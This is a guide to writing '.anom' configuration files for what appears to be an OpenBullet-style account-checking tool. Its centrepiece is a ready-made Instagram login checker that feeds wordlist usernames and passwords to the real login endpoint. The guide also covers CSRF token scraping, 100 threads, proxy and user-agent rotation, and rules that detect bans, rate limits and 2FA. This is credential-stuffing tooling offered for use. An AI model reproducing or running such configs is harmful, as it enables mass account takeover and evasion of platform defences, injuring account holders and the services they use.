# Anomaly (.anom) Configuration Guide

Anomaly configurations provide a streamlined approach to automated testing with a focus on simplicity and efficiency. They use a custom format optimized for high-performance checking.

## Basic Structure

Anomaly configs follow this general structure:

```
[SETTINGS]
Name=Config Name
Author=Your Name
Version=1.0

[REQUESTS]
# Request definitions

[PARSE]
# Parsing rules

[CHECK]
# Success/failure conditions
```

## Configuration Sections

### SETTINGS Section
```
[SETTINGS]
Name=Instagram Login Checker
Author=Your Name
Version=1.0
Threads=100
Timeout=30
ProxyType=HTTP
```

### REQUESTS Section
```
[REQUESTS]
GET https://www.instagram.com/ -> csrf_page
POST https://www.instagram.com/accounts/login/ajax/ -> login_response
    Content-Type: application/x-www-form-urlencoded
    X-CSRFToken: {csrf_token}
    X-Instagram-AJAX: 1
    User-Agent: {useragent}
    BODY: enc_password=#pwd={password}:{timestamp}&username={username}
```

### PARSE Section
```
[PARSE]
csrf_page -> csrf_token = /csrf_token":"([^"]+)"/
login_response -> auth_status = /"authenticated":(true|false)/
login_response -> user_id = /"userId":"([^"]+)"/
```

### CHECK Section
```
[CHECK]
SUCCESS: auth_status == "true"
FAIL: auth_status == "false"
BAN: response CONTAINS "rate_limit"
RETRY: response CONTAINS "checkpoint_required"
```

## Tutorial: Creating a Basic Config

### Step 1: Define Settings
```
[SETTINGS]
Name=Basic Login Checker
Author=Your Name
Version=1.0
Threads=50
Timeout=20
ProxyType=SOCKS5
FollowRedirects=true
```

### Step 2: Setup Requests
```
[REQUESTS]
# Initial page load to get CSRF token
GET https://example.com/login -> initial_page
    User-Agent: {useragent}

# Login attempt
POST https://example.com/login -> login_result
    Content-Type: application/x-www-form-urlencoded
    User-Agent: {useragent}
    Referer: https://example.com/login
    BODY: username={username}&password={password}&csrf_token={csrf_token}
```

### Step 3: Define Parsing Rules
```
[PARSE]
initial_page -> csrf_token = /name="csrf_token" value="([^"]+)"/
login_result -> login_status = /"status":"([^"]+)"/
login_result -> error_msg = /"message":"([^"]+)"/
```

### Step 4: Setup Success Conditions
```
[CHECK]
SUCCESS: login_status == "success"
FAIL: login_status == "failed"
BAN: response CONTAINS "IP blocked"
RETRY: response CONTAINS "Too many attempts"
CUSTOM: login_status == "requires_2fa" -> 2FA_REQUIRED
```

## Variables and Placeholders

- `{username}` - Username from wordlist
- `{password}` - Password from wordlist
- `{useragent}` - Random user agent
- `{proxy}` - Proxy from list
- `{timestamp}` - Current timestamp
- `{random_string}` - Random alphanumeric string

## Advanced Features

### Conditional Requests
```
[REQUESTS]
GET https://api.example.com/data -> data_response
    IF: previous_request_success
    User-Agent: {useragent}

POST https://api.example.com/process -> process_response
    IF: data_response CONTAINS "ready"
    Content-Type: application/json
    BODY: {"data": "{parsed_data}"}
```

### Loops and Sequences
```
[SEQUENCE]
REPEAT 3 TIMES:
    GET https://api.example.com/retry -> retry_response
    IF: retry_response CONTAINS "success"
        BREAK
    END
END
```

### Custom Functions
```
[FUNCTIONS]
EXTRACT_TOKEN(response) = REGEX(response, /token["\s]*:[\s"]*([^"',\s}]+)/)
VALIDATE_EMAIL(email) = REGEX(email, /^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/)
```

## Best Practices

1. **Use descriptive section names** for clarity
2. **Test parsing rules** with sample responses
3. **Include multiple check conditions** for robust validation
4. **Use appropriate thread counts** based on target limits
5. **Monitor for rate limiting** and adjust accordingly

## Common Patterns

### API Key Extraction
```
[PARSE]
response -> api_key = /"api_key":"([^"]+)"/
response -> session_id = /session["\s]*:[\s"]*([^"',\s}]+)/
```

### Cookie Management
```
[REQUESTS]
GET https://example.com/ -> initial
    User-Agent: {useragent}

# Cookies are automatically managed
POST https://example.com/api -> api_response
    Content-Type: application/json
    BODY: {"action": "login"}
```

### Multi-Step Authentication
```
[SEQUENCE]
# Step 1: Get login page
GET https://example.com/login -> login_page

# Step 2: Submit credentials
POST https://example.com/login -> auth_response
    BODY: username={username}&password={password}

# Step 3: Handle 2FA if required
IF: auth_response CONTAINS "2fa_required"
    POST https://example.com/2fa -> final_response
        BODY: code={2fa_code}
END
```

## Performance Optimization

- Use efficient regex patterns
- Minimize request count when possible
- Implement proper retry logic
- Use appropriate timeouts
- Monitor memory usage

## Example Complete Config

See `examples/anom/login_checker.anom` for a complete working example.

## Related Resources

- [Directory Structure Guide](../structure.md)
- [OpenBullet (.opk) Guide](opk-guide.md) - For JSON-based configs
- [LoliScript (.loli) Guide](loli-guide.md) - For scripting
- [Examples Directory](../../examples/anom/)